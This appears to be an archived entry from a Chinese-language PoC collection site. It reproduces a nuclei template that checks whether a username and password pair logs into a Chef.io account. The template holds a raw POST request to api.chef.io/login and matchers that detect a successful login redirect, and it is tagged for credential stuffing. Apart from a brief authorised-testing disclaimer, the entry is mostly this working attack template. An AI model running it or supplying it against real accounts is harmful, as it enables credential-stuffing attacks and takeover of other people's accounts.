---
title: 'chefio-login-check: Chef.io Login Check'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Chef.io
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/chefio-login-check.yaml
biupoc_url: https://poc.biu.life/ti/zwrGQdG7Jas9JbfsLsUd96JUk-gFSkHefUCjgdle3jJJFun9jreNGJuDAwBY1uO4tJmtSjoulw9F
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://manage.chef.io/
- https://console.chefiq.com/
- https://console.test.chefiq.com/
---

# chefio-login-check: Chef.io Login Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zwrGQdG7Jas9JbfsLsUd96JUk-gFSkHefUCjgdle3jJJFun9jreNGJuDAwBY1uO4tJmtSjoulw9F) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Chef.io
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Checks for a valid chef.io account.

## PoC

```yaml
id: chefio-login-check

info:
  name: Chef.io Login Check
  author: parthmalhotra,pdresearch
  severity: critical
  description: Checks for a valid chef.io account.
  reference:
    - https://owasp.org/www-community/attacks/Credential_stuffing
  metadata:
    max-request: 1
  tags: cloud,creds-stuffing,login-check,chefio,vuln

self-contained: true

http:
  - raw:
      - |
        POST https://api.chef.io/login HTTP/1.1
        Host: api.chef.io
        Content-Type: application/x-www-form-urlencoded

        utf8=%E2%9C%93&authenticity_token=&authenticity_token=&to=https://api.chef.io/login-success&username={{username}}&password={{password}}&commit=Sign+In

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'Location: https://api.chef.io/login-success'

      - type: status
        status:
          - 302
# digest: 4a0a0047304502200f0a690d466722638b5eb47824235d6e2b41a485c17a4209b33fbe47399d5f91022100d84619cc762a9d687fbf45ce2a0f2473d6320cdacb39a5ee138c518c469fdf7e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_chefio-login-check-chef-io-login-check.yaml`](../../pocs/2025/2025_chefio-login-check-chef-io-login-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/chefio-login-check.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://manage.chef.io/
- https://console.chefiq.com/
- https://console.test.chefiq.com/
